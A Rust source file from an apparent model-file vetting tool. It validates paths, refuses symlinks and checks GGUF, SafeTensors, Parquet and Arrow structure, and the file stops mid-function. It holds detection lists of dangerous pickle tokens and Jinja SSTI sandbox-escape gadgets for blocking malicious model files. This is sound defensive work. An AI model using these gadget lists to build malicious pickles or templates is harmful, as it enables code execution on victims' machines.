use crate::error::{OmogError, Result};
use chrono::Utc;
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::collections::{HashMap, HashSet};
use std::fs::{File, OpenOptions};
use std::io::Read;
use std::path::{Component, Path, PathBuf};

#[cfg(unix)]
use std::os::unix::fs::OpenOptionsExt;

const NTFS_FORBIDDEN_CHARS: &[char] = &['<', '>', ':', '"', '\\', '|', '?', '*'];
const NTFS_RESERVED_NAMES: &[&str] = &[
    "CON", "PRN", "AUX", "NUL", "COM1", "COM2", "COM3", "COM4", "COM5", "COM6", "COM7", "COM8",
    "COM9", "LPT1", "LPT2", "LPT3", "LPT4", "LPT5", "LPT6", "LPT7", "LPT8", "LPT9",
];

const PICKLE_EXTENSIONS: &[&str] = &["pkl", "pickle", "bin", "pt", "pth", "ckpt"];
const SUSPICIOUS_SCRIPT_EXTS: &[&str] = &[
    "sh", "bash", "zsh", "py", "pyw", "bat", "cmd", "ps1", "exe", "dll", "so", "dylib", "vbs",
    "js", "mjs", "com", "scr",
];
const DANGEROUS_PICKLE_TOKENS: &[&str] = &[
    "posix",
    "nt",
    "os",
    "subprocess",
    "builtins",
    "__builtin__",
    "eval",
    "exec",
    "importlib",
    "sys",
    "socket",
    "shutil",
    "urllib",
    "requests",
    "__reduce__",
    "__reduce_ex__",
    "system",
    "popen",
];

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct VettingCheckResult {
    pub check_name: String,
    pub passed: bool,
    pub severity: String, // "info" | "warning" | "critical"
    pub failing_file: Option<String>,
    pub reason: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct QuarantineReport {
    pub transfer_id: String,
    pub failing_file: String,
    pub check_name: String,
    pub severity: String,
    pub reason: String,
    pub remediation_steps: Vec<String>,
    pub quarantined_at: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct FileVerifyResult {
    pub relative_path: String,
    pub size_bytes: u64,
    pub sha256: String,
    pub format: String,
    pub header_ok: bool,
    pub has_pickle: bool,
    pub warnings: Vec<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct VerifyReport {
    pub passed: bool,
    /// "vetted" | "unvetted" | "quarantined"
    pub vetting_status: String,
    pub checks: Vec<VettingCheckResult>,
    pub quarantine_report: Option<QuarantineReport>,
    pub files: Vec<FileVerifyResult>,
    pub errors: Vec<String>,
    pub warnings: Vec<String>,
}

pub fn validate_relative_path(rel: &Path) -> Result<()> {
    if rel.is_absolute() {
        return Err(OmogError::UnsafePath {
            path: rel.to_path_buf(),
            reason: "absolute paths are forbidden in torrent/package metadata".into(),
        });
    }
    let mut has_normal = false;
    for comp in rel.components() {
        match comp {
            Component::ParentDir => {
                return Err(OmogError::UnsafePath {
                    path: rel.to_path_buf(),
                    reason: "parent directory traversal ('..') is forbidden".into(),
                });
            }
            Component::RootDir | Component::Prefix(_) => {
                return Err(OmogError::UnsafePath {
                    path: rel.to_path_buf(),
                    reason: "rooted path component is forbidden".into(),
                });
            }
            Component::CurDir => {}
            Component::Normal(os_seg) => {
                has_normal = true;
                let seg = os_seg.to_str().ok_or_else(|| OmogError::UnsafePath {
                    path: rel.to_path_buf(),
                    reason: "non-UTF-8 path segment".into(),
                })?;
                if seg.is_empty() {
                    return Err(OmogError::UnsafePath {
                        path: rel.to_path_buf(),
                        reason: "empty path segment".into(),
                    });
                }
                if seg.ends_with('.') || seg.ends_with(' ') {
                    return Err(OmogError::UnsafePath {
                        path: rel.to_path_buf(),
                        reason: format!("NTFS trailing dot or space in '{seg}'"),
                    });
                }
                if seg
                    .chars()
                    .any(|c| c.is_control() || NTFS_FORBIDDEN_CHARS.contains(&c))
                {
                    return Err(OmogError::UnsafePath {
                        path: rel.to_path_buf(),
                        reason: format!("NTFS forbidden character in '{seg}'"),
                    });
                }
                let stem = seg.split('.').next().unwrap_or(seg).to_ascii_uppercase();
                if NTFS_RESERVED_NAMES.contains(&stem.as_str()) {
                    return Err(OmogError::UnsafePath {
                        path: rel.to_path_buf(),
                        reason: format!("NTFS reserved device name '{seg}'"),
                    });
                }
            }
        }
    }
    if !has_normal {
        return Err(OmogError::UnsafePath {
            path: rel.to_path_buf(),
            reason: "empty relative path".into(),
        });
    }
    Ok(())
}

pub fn check_case_collisions(paths: &[PathBuf]) -> Result<()> {
    let mut seen: HashSet<String> = HashSet::new();
    for p in paths {
        validate_relative_path(p)?;
        let key = p.to_string_lossy().to_ascii_lowercase();
        if !seen.insert(key) {
            return Err(OmogError::UnsafePath {
                path: p.clone(),
                reason: "case-insensitive filename collision for NTFS target".into(),
            });
        }
    }
    Ok(())
}

pub fn open_nofollow(path: &Path) -> Result<File> {
    let meta = std::fs::symlink_metadata(path)?;
    if meta.file_type().is_symlink() {
        return Err(OmogError::UnsafePath {
            path: path.to_path_buf(),
            reason: "symlinks are forbidden".into(),
        });
    }
    if !meta.file_type().is_file() {
        return Err(OmogError::UnsafePath {
            path: path.to_path_buf(),
            reason: "expected a regular file".into(),
        });
    }
    let mut opts = OpenOptions::new();
    opts.read(true);
    #[cfg(unix)]
    {
        opts.custom_flags(libc_o_nofollow());
    }
    Ok(opts.open(path)?)
}

#[cfg(unix)]
fn libc_o_nofollow() -> i32 {
    #[cfg(all(target_os = "linux", any(target_arch = "aarch64", target_arch = "arm")))]
    {
        0o100000
    }
    #[cfg(all(target_os = "linux", not(any(target_arch = "aarch64", target_arch = "arm"))))]
    {
        0o400000
    }
    #[cfg(not(target_os = "linux"))]
    {
        0x0100
    }
}

pub fn sha256_file(path: &Path) -> Result<(String, u64)> {
    let mut f = open_nofollow(path)?;
    let mut hasher = Sha256::new();
    let mut buf = [0u8; 64 * 1024];
    let mut total = 0u64;
    loop {
        let n = f.read(&mut buf)?;
        if n == 0 {
            break;
        }
        hasher.update(&buf[..n]);
        total += n as u64;
    }
    Ok((hex::encode(hasher.finalize()), total))
}

/// Scans a byte slice for Python pickle protocol headers and dangerous code-execution opcodes/imports.
pub fn scan_pickle_bytes(data: &[u8]) -> (bool, Option<String>) {
    if data.is_empty() {
        return (false, None);
    }
    let is_proto_header = data.len() >= 2 && data[0] == 0x80 && (2..=5).contains(&data[1]);
    let has_reduce_opcode = data.contains(&b'R') || data.contains(&0x93) || data.contains(&0x81);

    let mut found_tokens: Vec<&str> = Vec::new();
    for tok in DANGEROUS_PICKLE_TOKENS {
        let tb = tok.as_bytes();
        if tb.len() > data.len() {
            continue;
        }
        for pos in 0..=(data.len() - tb.len()) {
            if &data[pos..pos + tb.len()] == tb {
                let before = if pos > 0 { data[pos - 1] } else { 0 };
                let after = data.get(pos + tb.len()).copied().unwrap_or(0);
                let boundary_before = pos == 0
                    || before == b'c'
                    || before == b'\n'
                    || before < 0x20
                    || before == b'.';
                let boundary_after =
                    after == 0 || after == b'\n' || after < 0x20 || after == b'.';
                if boundary_before && boundary_after {
                    found_tokens.push(tok);
                    break;
                }
            }
        }
    }

    let is_pickle = is_proto_header || (!found_tokens.is_empty() && has_reduce_opcode);
    if is_pickle && !found_tokens.is_empty() && has_reduce_opcode {
        let joined = found_tokens.join(", ");
        return (
            true,
            Some(format!(
                "malicious pickle code-execution payload detected (dangerous symbols: {joined})"
            )),
        );
    }
    (is_pickle, None)
}

/// Inspects a file for raw pickle or zip-wrapped PyTorch checkpoint (`PK\x03\x04` containing `*.pkl`).
pub fn scan_file_for_pickle(path: &Path) -> Result<(bool, Option<String>)> {
    let ext = path
        .extension()
        .and_then(|s| s.to_str())
        .unwrap_or("")
        .to_ascii_lowercase();
    let mut f = open_nofollow(path)?;
    let mut prefix = [0u8; 4];
    let n = f.read(&mut prefix)?;
    let slice = &prefix[..n];

    // Check zip-wrapped PyTorch checkpoint (PK\x03\x04)
    if slice.len() >= 4 && slice == b"PK\x03\x04" {
        let file = open_nofollow(path)?;
        if let Ok(mut archive) = zip::ZipArchive::new(file) {
            for i in 0..archive.len() {
                if let Ok(entry) = archive.by_index(i) {
                    let orig_name = entry.name().to_string();
                    let ename = orig_name.to_ascii_lowercase();
                    if ename.ends_with(".pkl") || ename.ends_with(".pickle") || ename.ends_with("/data.pkl") {
                        let mut buf = Vec::new();
                        let cap = entry.size().min(4 * 1024 * 1024) as usize;
                        buf.reserve(cap);
                        let _ = entry.take(4 * 1024 * 1024).read_to_end(&mut buf);
                        let (_, danger) = scan_pickle_bytes(&buf);
                        if let Some(reason) = danger {
                            return Ok((
                                true,
                                Some(format!(
                                    "PyTorch zip checkpoint entry '{}' failed pickle scan: {reason}",
                                    orig_name
                                )),
                            ));
                        }
                        return Ok((true, None));
                    }
                }
            }
        }
    }

    // Raw pickle scan for pickle extensions or pickle magic header (0x80 0x02..=0x05)
    let is_pickle_magic = slice.len() >= 2 && slice[0] == 0x80 && (2..=5).contains(&slice[1]);
    if PICKLE_EXTENSIONS.contains(&ext.as_str()) || is_pickle_magic {
        let f2 = open_nofollow(path)?;
        let mut buf = Vec::new();
        let _ = f2.take(4 * 1024 * 1024).read_to_end(&mut buf);
        let (is_pkl, danger) = scan_pickle_bytes(&buf);
        if let Some(reason) = danger {
            return Ok((true, Some(reason)));
        }
        if is_pkl || matches!(ext.as_str(), "pkl" | "pickle") {
            return Ok((true, None));
        }
    }

    Ok((false, None))
}

/// Official GGML quantization/data type block layout: (block_size_elements, type_size_bytes).
/// Unknown future GGML type IDs return None so we still bounds-check tensor offsets without
/// false-positive failures on newly introduced quantization formats.
fn ggml_type_layout(ggml_type: u32) -> Option<(u64, u64)> {
    match ggml_type {
        0 => Some((1, 4)),      // F32
        1 => Some((1, 2)),      // F16
        2 => Some((32, 18)),    // Q4_0
        3 => Some((32, 20)),    // Q4_1
        6 => Some((32, 22)),    // Q5_0
        7 => Some((32, 24)),    // Q5_1
        8 => Some((32, 34)),    // Q8_0
        9 => Some((32, 36)),    // Q8_1
        10 => Some((256, 84)),  // Q2_K
        11 => Some((256, 110)), // Q3_K
        12 => Some((256, 144)), // Q4_K
        13 => Some((256, 176)), // Q5_K
        14 => Some((256, 210)), // Q6_K
        15 => Some((256, 292)), // Q8_K
        16 => Some((256, 66)),  // IQ2_XXS
        17 => Some((256, 74)),  // IQ2_XS
        18 => Some((256, 98)),  // IQ3_XXS
        19 => Some((256, 50)),  // IQ1_S
        20 => Some((32, 18)),   // IQ4_NL
        21 => Some((256, 110)), // IQ3_S
        22 => Some((256, 82)),  // IQ2_S
        23 => Some((256, 136)), // IQ4_XS
        24 => Some((1, 1)),     // I8
        25 => Some((1, 2)),     // I16
        26 => Some((1, 4)),     // I32
        27 => Some((1, 8)),     // I64
        28 => Some((1, 8)),     // F64
        29 => Some((256, 56)),  // IQ1_M
        30 => Some((1, 2)),     // BF16
        34 => Some((256, 54)),  // TQ1_0
        35 => Some((256, 66)),  // TQ2_0
        39 => Some((32, 17)),   // MXFP4
        _ => None,
    }
}

fn gguf_align_up(val: u64, align: u64) -> Option<u64> {
    if align == 0 {
        return None;
    }
    let rem = val % align;
    if rem == 0 {
        Some(val)
    } else {
        val.checked_add(align - rem)
    }
}

fn gguf_scalar_size(vtype: u32) -> Option<u64> {
    match vtype {
        0 | 1 | 7 => Some(1),    // UINT8, INT8, BOOL
        2 | 3 => Some(2),        // UINT16, INT16
        4..=6 => Some(4),    // UINT32, INT32, FLOAT32
        10..=12 => Some(8), // UINT64, INT64, FLOAT64
        _ => None,
    }
}

const GGUF_TEMPLATE_DANGEROUS_SUBSTRS: &[&str] = &[
    "__class__",
    "__mro__",
    "__subclasses__",
    "__globals__",
    "__builtins__",
    "__import__",
    "__init__",
    "__getattribute__",
    "__dict__",
    "__code__",
    "__reduce__",
    "__reduce_ex__",
    "namespace.__init__",
    "os.popen",
    "os.system",
    "os.exec",
    "os.spawn",
    "subprocess",
    "importlib",
    "shutil.",
    "request.application",
    "self._templatereference",
];

const GGUF_TEMPLATE_CALL_GADGETS: &[&str] = &[
    "eval(",
    "exec(",
    "open(",
    "getattr(",
    "setattr(",
    "delattr(",
    "popen(",
    "system(",
];

const GGUF_TEMPLATE_GLOBAL_GADGETS: &[&str] = &["cycler", "joiner", "lipsum"];

fn is_ident_byte(b: u8) -> bool {
    b.is_ascii_alphanumeric() || b == b'_'
}

fn find_word_prefixed(haystack: &str, needle: &str) -> bool {
    let bytes = haystack.as_bytes();
    let mut start = 0usize;
    while let Some(rel) = haystack[start..].find(needle) {
        let idx = start + rel;
        let left_ok = idx == 0 || !is_ident_byte(bytes[idx - 1]);
        if left_ok {
            return true;
        }
        start = idx + 1;
    }
    false
}

fn find_jinja_global_gadget(haystack: &str, name: &str) -> bool {
    let bytes = haystack.as_bytes();
    let mut start = 0usize;
    while let Some(rel) = haystack[start..].find(name) {
        let idx = start + rel;
        let end = idx + name.len();
        let left_ok = idx == 0 || !is_ident_byte(bytes[idx - 1]);
        let right_ok = if end >= bytes.len() {
            false
        } else {
            let mut j = end;
            while j < bytes.len() && (bytes[j] == b' ' || bytes[j] == b'\t') {
                j += 1;
            }
            j < bytes.len() && matches!(bytes[j], b'.' | b'(' | b'[')
        };
        if left_ok && right_ok {
            return true;
        }
        start = idx + 1;
    }
    false
}

/// Scans a GGUF metadata template string (e.g. tokenizer.chat_template) for Jinja2 SSTI
/// or Python sandbox escape gadgets without false-positiving on normal chat templates.
pub fn scan_gguf_template_ssti(template: &str) -> Option<&'static str> {
    let lower = template.to_ascii_lowercase();
    for &pat in GGUF_TEMPLATE_DANGEROUS_SUBSTRS {
        if lower.contains(pat) {
            return Some(pat);
        }
    }
    for &pat in GGUF_TEMPLATE_CALL_GADGETS {
        if find_word_prefixed(&lower, pat) {
            return Some(pat);
        }
    }
    GGUF_TEMPLATE_GLOBAL_GADGETS
        .iter()
        .copied()
        .find(|&name| find_jinja_global_gadget(&lower, name))
}

struct GgufCursor {
    reader: std::io::BufReader<File>,
    pos: u64,
    file_len: u64,
}

impl GgufCursor {
    fn new(file: File, file_len: u64) -> Self {
        Self {
            reader: std::io::BufReader::with_capacity(128 * 1024, file),
            pos: 0,
            file_len,
        }
    }

    fn read_exact(&mut self, buf: &mut [u8]) -> std::io::Result<()> {
        self.reader.read_exact(buf)?;
        self.pos += buf.len() as u64;
        Ok(())
    }

    fn read_u32(&mut self) -> std::io::Result<u32> {
        let mut b = [0u8; 4];
        self.read_exact(&mut b)?;
        Ok(u32::from_le_bytes(b))
    }

    fn read_u64(&mut self) -> std::io::Result<u64> {
        let mut b = [0u8; 8];
        self.read_exact(&mut b)?;
        Ok(u64::from_le_bytes(b))
    }

    fn skip(&mut self, n: u64) -> std::result::Result<(), String> {
        let end = self
            .pos
            .checked_add(n)
            .ok_or_else(|| "GGUF offset overflow".to_string())?;
        if end > self.file_len {
            return Err(format!(
                "GGUF skip of {n} bytes at offset {} exceeds file size {}",
                self.pos, self.file_len
            ));
        }
        let n_i64 = i64::try_from(n).map_err(|_| "GGUF skip length overflow".to_string())?;
        self.reader
            .seek_relative(n_i64)
            .map_err(|e| format!("GGUF seek error: {e}"))?;
        self.pos = end;
        Ok(())
    }

    fn read_string(&mut self, capture_limit: Option<usize>) -> std::result::Result<Option<String>, String> {
        let len = self
            .read_u64()
            .map_err(|e| format!("truncated GGUF string length: {e}"))?;
        let end = self
            .pos
            .checked_add(len)
            .ok_or_else(|| "GGUF string length overflow".to_string())?;
        if end > self.file_len {
            return Err(format!(
                "GGUF string length {len} at offset {} exceeds file size {}",
                self.pos, self.file_len
            ));
        }
        if let Some(max_cap) = capture_limit {
            let to_read = (len as usize).min(max_cap);
            let mut buf = vec![0u8; to_read];
            self.read_exact(&mut buf)
                .map_err(|e| format!("truncated GGUF string payload: {e}"))?;
            let rem = len - to_read as u64;
            if rem > 0 {
                self.skip(rem)?;
            }
            Ok(Some(String::from_utf8_lossy(&buf).into_owned()))
        } else {
            self.skip(len)?;
            Ok(None)
        }
    }

    fn skip_or_read_value(
        &mut self,
        vtype: u32,
        capture_u32: bool,
        capture_strings: Option<&mut Vec<String>>,
        depth: u8,
    ) -> std::result::Result<Option<u32>, String> {
        if depth > 8 {
            return Err("GGUF metadata array nesting depth exceeded".into());
        }
        if let Some(sz) = gguf_scalar_size(vtype) {
            if self.pos.checked_add(sz).is_none_or(|e| e > self.file_len) {
                return Err("truncated GGUF scalar metadata value".into());
            }
            if capture_u32 && vtype == 4 {
                let v = self
                    .read_u32()
                    .map_err(|e| format!("truncated GGUF uint32: {e}"))?;
                return Ok(Some(v));
            }
            self.skip(sz)?;
            return Ok(None);
        }
        match vtype {
            8 => {
                let cap = if capture_strings.is_some() {
                    Some(4 * 1024 * 1024)
                } else {
                    None
                };
                if let Some(s) = self.read_string(cap)?
                    && let Some(out) = capture_strings
                {
                    out.push(s);
                }
                Ok(None)
            }
            9 => {
                let elem_type = self
                    .read_u32()
                    .map_err(|e| format!("truncated GGUF array element type: {e}"))?;
                let count = self
                    .read_u64()
                    .map_err(|e| format!("truncated GGUF array length: {e}"))?;
                if let Some(esz) = gguf_scalar_size(elem_type) {
                    let total = count
                        .checked_mul(esz)
                        .ok_or_else(|| "GGUF array byte length overflow".to_string())?;
                    self.skip(total)?;
                } else {
                    if count > 5_000_000 {
                        return Err(format!("GGUF metadata array length {count} out of bounds"));
                    }
                    let mut sink = capture_strings;
                    for _ in 0..count {
                        self.skip_or_read_value(elem_type, false, sink.as_deref_mut(), depth + 1)?;
                    }
                }
                Ok(None)
            }
            _ => Err(format!("unsupported GGUF metadata value type {vtype}")),
        }
    }
}

fn inspect_gguf_deep(path: &Path, file_len: u64) -> Result<(String, bool, Option<String>, Vec<String>)> {
    let f = open_nofollow(path)?;
    if file_len < 24 {
        return Ok((
            "gguf".into(),
            false,
            Some("GGUF file has invalid magic or truncated 24-byte header".into()),
            vec![],
        ));
    }
    let mut cur = GgufCursor::new(f, file_len);
    let mut magic = [0u8; 4];
    if cur.read_exact(&mut magic).is_err() || &magic != b"GGUF" {
        return Ok((
            "gguf".into(),
            false,
            Some("GGUF file has invalid magic or truncated 24-byte header".into()),
            vec![],
        ));
    }
    let version = match cur.read_u32() {
        Ok(v) => v,
        Err(e) => return Ok(("gguf".into(), false, Some(format!("truncated GGUF header: {e}")), vec![])),
    };
    let tensor_count = match cur.read_u64() {
        Ok(v) => v,
        Err(e) => return Ok(("gguf".into(), false, Some(format!("truncated GGUF header: {e}")), vec![])),
    };
    let kv_count = match cur.read_u64() {
        Ok(v) => v,
        Err(e) => return Ok(("gguf".into(), false, Some(format!("truncated GGUF header: {e}")), vec![])),
    };
    if !(2..=3).contains(&version) {
        return Ok((
            "gguf".into(),
            false,
            Some(format!("unsupported GGUF version {version} (expected 2 or 3)")),
            vec![],
        ));
    }
    if tensor_count > 1_000_000 || kv_count > 1_000_000 {
        return Ok((
            "gguf".into(),
            false,
            Some(format!(
                "GGUF header bounds exceeded (tensor_count={tensor_count}, kv_count={kv_count})"
            )),
            vec![],
        ));
    }

    let mut alignment: u64 = 32;
    let mut warnings: Vec<String> = Vec::new();

    for _ in 0..kv_count {
        let key = match cur.read_string(Some(1024)) {
            Ok(Some(k)) => k,
            Ok(None) => String::new(),
            Err(reason) => return Ok(("gguf".into(), false, Some(reason), warnings)),
        };
        let vtype = match cur.read_u32() {
            Ok(v) => v,
            Err(e) => {
                return Ok((
                    "gguf".into(),
                    false,
                    Some(format!("truncated GGUF KV value type for '{key}': {e}")),
                    warnings,
                ));
            }
        };
        let key_lower = key.to_ascii_lowercase();
        let is_alignment = key_lower == "general.alignment";
        let is_template_key = key_lower.contains("chat_template") || key_lower.contains("template");
        let mut templates: Vec<String> = Vec::new();
        let captured_u32 = match cur.skip_or_read_value(
            vtype,
            is_alignment,
            if is_template_key { Some(&mut templates) } else { None },
            0,
        ) {
            Ok(v) => v,
            Err(reason) => {
                return Ok((
                    "gguf".into(),
                    false,
                    Some(format!("GGUF KV '{key}': {reason}")),
                    warnings,
                ));
            }
        };
        if is_alignment && let Some(a) = captured_u32 {
            if a == 0 || a > 16 * 1024 * 1024 {
                return Ok((
                    "gguf".into(),
                    false,
                    Some(format!("GGUF general.alignment={a} is out of valid bounds")),
                    warnings,
                ));
            }
            alignment = a as u64;
        }
        for tmpl in &templates {
            if let Some(gadget) = scan_gguf_template_ssti(tmpl) {
                return Ok((
                    "gguf".into(),
                    false,
                    Some(format!(
                        "GGUF metadata '{key}' contains dangerous Jinja SSTI / escape gadget '{gadget}'"
                    )),
                    warnings,
                ));
            }
        }
    }

    struct TensorMeta {
        name: String,
        dims: Vec<u64>,
        ggml_type: u32,
        offset: u64,
    }
    let mut tensors: Vec<TensorMeta> = Vec::with_capacity((tensor_count as usize).min(4096));
    for _ in 0..tensor_count {
        let name = match cur.read_string(Some(512)) {
            Ok(Some(n)) => n,
            Ok(None) => String::new(),
            Err(reason) => return Ok(("gguf".into(), false, Some(reason), warnings)),
        };
        let n_dims = match cur.read_u32() {
            Ok(n) if n <= 16 => n,
            Ok(n) => {
                return Ok((
                    "gguf".into(),
                    false,
                    Some(format!("GGUF tensor '{name}' has invalid n_dimensions={n}")),
                    warnings,
                ));
            }
            Err(e) => {
                return Ok((
                    "gguf".into(),
                    false,
                    Some(format!("truncated GGUF tensor '{name}' dimensions: {e}")),
                    warnings,
                ));
            }
        };
        let mut dims = Vec::with_capacity(n_dims as usize);
        for _ in 0..n_dims {
            match cur.read_u64() {
                Ok(d) => dims.push(d),
                Err(e) => {
                    return Ok((
                        "gguf".into(),
                        false,
                        Some(format!("truncated GGUF tensor '{name}' shape: {e}")),
                        warnings,
                    ));
                }
            }
        }
        let ggml_type = match cur.read_u32() {
            Ok(t) => t,
            Err(e) => {
                return Ok((
                    "gguf".into(),
                    false,
                    Some(format!("truncated GGUF tensor '{name}' type: {e}")),
                    warnings,
                ));
            }
        };
        let offset = match cur.read_u64() {
            Ok(o) => o,
            Err(e) => {
                return Ok((
                    "gguf".into(),
                    false,
                    Some(format!("truncated GGUF tensor '{name}' offset: {e}")),
                    warnings,
                ));
            }
        };
        tensors.push(TensorMeta {
            name,
            dims,
            ggml_type,
            offset,
        });
    }

    let pos_after_tensors = cur.pos;

    if tensor_count > 0 {
        let Some(tensor_data_start) = gguf_align_up(pos_after_tensors, alignment) else {
            return Ok((
                "gguf".into(),
                false,
                Some("GGUF tensor data alignment overflow".into()),
                warnings,
            ));
        };
        if tensor_data_start > file_len {
            return Ok((
                "gguf".into(),
                false,
                Some(format!(
                    "GGUF tensor data start ({tensor_data_start}) exceeds file size ({file_len})"
                )),
                warnings,
            ));
        }

        let mut all_types_known = true;
        let mut max_tensor_end = tensor_data_start;

        for t in &tensors {
            let Some(t_start) = tensor_data_start.checked_add(t.offset) else {
                return Ok((
                    "gguf".into(),
                    false,
                    Some(format!("GGUF tensor '{}' offset overflow", t.name)),
                    warnings,
                ));
            };
            if t_start > file_len {
                return Ok((
                    "gguf".into(),
                    false,
                    Some(format!(
                        "GGUF tensor '{}' offset {t_start} exceeds file size {file_len}",
                        t.name
                    )),
                    warnings,
                ));
            }
            if let Some((block_size, type_size)) = ggml_type_layout(t.ggml_type) {
                let tensor_bytes: u64 = if t.dims.is_empty() {
                    0
                } else {
                    let row_blocks = t.dims[0].div_ceil(block_size);
                    let mut total_blocks = row_blocks;
                    for &d in &t.dims[1..] {
                        let Some(next) = total_blocks.checked_mul(d) else {
                            return Ok((
                                "gguf".into(),
                                false,
                                Some(format!("GGUF tensor '{}' dimension overflow", t.name)),
                                warnings,
                            ));
                        };
                        total_blocks = next;
                    }
                    let Some(bytes) = total_blocks.checked_mul(type_size) else {
                        return Ok((
                            "gguf".into(),
                            false,
                            Some(format!("GGUF tensor '{}' byte size overflow", t.name)),
                            warnings,
                        ));
                    };
                    bytes
                };
                let Some(t_end) = t_start.checked_add(tensor_bytes) else {
                    return Ok((
                        "gguf".into(),
                        false,
                        Some(format!("GGUF tensor '{}' end offset overflow", t.name)),
                        warnings,
                    ));
                };
                if t_end > file_len {
                    return Ok((
                        "gguf".into(),
                        false,
                        Some(format!(
                            "GGUF tensor '{}' byte range [{t_start}, {t_end}] exceeds file size {file_len}",
                            t.name
                        )),
                        warnings,
                    ));
                }
                if t_end > max_tensor_end {
                    max_tensor_end = t_end;
                }
            } else {
                all_types_known = false;
                if t_start == file_len {
                    return Ok((
                        "gguf".into(),
                        false,
                        Some(format!(
                            "GGUF tensor '{}' (ggml_type={}) starts at EOF ({file_len})",
                            t.name, t.ggml_type
                        )),
                        warnings,
                    ));
                }
            }
        }

        if all_types_known {
            let expected_end = gguf_align_up(max_tensor_end, alignment).unwrap_or(max_tensor_end);
            if file_len > expected_end {
                let trailing = file_len - expected_end;
                return Ok((
                    "gguf".into(),
                    false,
                    Some(format!(
                        "GGUF file has {trailing} unexpected trailing bytes past aligned tensor payload end ({expected_end})"
                    )),
                    warnings,
                ));
            }
        } else {
            warnings.push(
                "GGUF contains newer/unknown GGML tensor type ID(s); skipped trailing-bytes check".into(),
            );
        }
    }

    Ok(("gguf".into(), true, None, warnings))
}

/// Validates GGUF and SafeTensors headers AND payload bounds.
pub fn inspect_header_and_bounds(path: &Path) -> Result<(String, bool, Option<String>, Vec<String>)> {
    let mut f = open_nofollow(path)?;
    let file_len = f.metadata()?.len();
    let mut head = [0u8; 64];
    let n = f.read(&mut head)?;
    let slice = &head[..n];
    let name_lower = path
        .file_name()
        .and_then(|s| s.to_str())
        .unwrap_or("")
        .to_ascii_lowercase();

    // 1. GGUF deep validation (header, KV metadata + chat_template SSTI scan, tensor bounds & trailing bytes)
    if name_lower.ends_with(".gguf") || (slice.len() >= 4 && &slice[0..4] == b"GGUF") {
        return inspect_gguf_deep(path, file_len);
    }

    // 2. SafeTensors validation (header JSON + tensor byte offset bounds)
    if name_lower.ends_with(".safetensors") {
        if slice.len() < 8 {
            return Ok((
                "safetensors".into(),
                false,
                Some("SafeTensors file shorter than 8-byte header length".into()),
                vec![],
            ));
        }
        let header_len = u64::from_le_bytes([
            slice[0], slice[1], slice[2], slice[3], slice[4], slice[5], slice[6], slice[7],
        ]);
        if header_len == 0 || header_len > 100 * 1024 * 1024 || 8 + header_len > file_len {
            return Ok((
                "safetensors".into(),
                false,
                Some(format!(
                    "SafeTensors header length {header_len} out of bounds for file size {file_len}"
                )),
                vec![],
            ));
        }
        let mut f2 = open_nofollow(path)?;
        let mut prefix = [0u8; 8];
        f2.read_exact(&mut prefix)?;
        let mut hdr_buf = vec![0u8; header_len as usize];
        f2.read_exact(&mut hdr_buf)?;
        let parsed: serde_json::Value = match serde_json::from_slice(&hdr_buf) {
            Ok(v) => v,
            Err(e) => {
                return Ok((
                    "safetensors".into(),
                    false,
                    Some(format!("SafeTensors header is invalid JSON: {e}")),
                    vec![],
                ));
            }
        };
        let Some(map) = parsed.as_object() else {
            return Ok((
                "safetensors".into(),
                false,
                Some("SafeTensors header must be a JSON object".into()),
                vec![],
            ));
        };
        let payload_len = file_len - (8 + header_len);
        for (tensor_name, val) in map {
            if tensor_name == "__metadata__" {
                continue;
            }
            if let Some(offsets) = val.get("data_offsets").and_then(|o| o.as_array()) {
                if offsets.len() != 2 {
                    return Ok((
                        "safetensors".into(),
                        false,
                        Some(format!(
                            "SafeTensors tensor '{tensor_name}' has invalid data_offsets length"
                        )),
                        vec![],
                    ));
                }
                let start = offsets[0].as_u64();
                let end = offsets[1].as_u64();
                match (start, end) {
                    (Some(s), Some(e)) if s <= e && e <= payload_len => {}
                    (Some(s), Some(e)) => {
                        return Ok((
                            "safetensors".into(),
                            false,
                            Some(format!(
                                "SafeTensors tensor '{tensor_name}' byte range [{s}, {e}] exceeds payload size {payload_len}"
                            )),
                            vec![],
                        ));
                    }
                    _ => {
                        return Ok((
                            "safetensors".into(),
                            false,
                            Some(format!(
                                "SafeTensors tensor '{tensor_name}' has non-integer data_offsets"
                            )),
                            vec![],
                        ));
                    }
                }
            }
        }
        return Ok(("safetensors".into(), true, None, vec![]));
    }

    // 3. Dataset format header & structure sanity checks
    if name_lower.ends_with(".parquet") {
        use std::io::{Seek, SeekFrom};
        if file_len < 12 {
            return Ok((
                "parquet".into(),
                false,
                Some("Parquet file shorter than 12-byte PAR1 header + footer".into()),
                vec![],
            ));
        }
        if slice.len() < 4 || &slice[0..4] != b"PAR1" {
            return Ok((
                "parquet".into(),
                false,
                Some("Parquet file missing PAR1 header magic".into()),
                vec![],
            ));
        }
        let mut f2 = open_nofollow(path)?;
        f2.seek(SeekFrom::Start(file_len - 8))?;
        let mut tail = [0u8; 8];
        f2.read_exact(&mut tail)?;
        if &tail[4..8] != b"PAR1" {
            return Ok((
                "parquet".into(),
                false,
                Some("Parquet file missing PAR1 footer magic".into()),
                vec![],
            ));
        }
        let footer_meta_len = u32::from_le_bytes([tail[0], tail[1], tail[2], tail[3]]) as u64;
        if footer_meta_len > file_len - 12 {
            return Ok((
                "parquet".into(),
                false,
                Some(format!(
                    "Parquet footer metadata length {footer_meta_len} exceeds file payload bounds ({file_len} bytes)"
                )),
                vec![],
            ));
        }
        return Ok(("parquet".into(), true, None, vec![]));
    }

    if name_lower.ends_with(".arrow")
        || name_lower.ends_with(".ipc")
        || name_lower.ends_with(".feather")
    {
        use std::io::{Seek, SeekFrom};
        if file_len >= 12 && slice.len() >= 6 && &slice[0..6] == b"ARROW1" {
            let mut f2 = open_nofollow(path)?;
            f2.seek(SeekFrom::Start(file_len - 6))?;
            let mut tail = [0u8; 6];
            f2.read_exact(&mut tail)?;
            if &tail != b"ARROW1" {
                return Ok((
                    "arrow".into(),
                    false,
                    Some("Arrow IPC file missing trailing ARROW1 footer magic".into()),
                    vec![],
                ));
            }
            return Ok(("arrow".into(), true, None, vec![]));
        }
        if slice.len() >= 4 && slice[0..4] == [0xff, 0xff, 0xff, 0xff] {
            return Ok(("arrow".into(), true, None, vec![]));
        }
        if name_lower.ends_with(".feather")
            && file_len >= 8
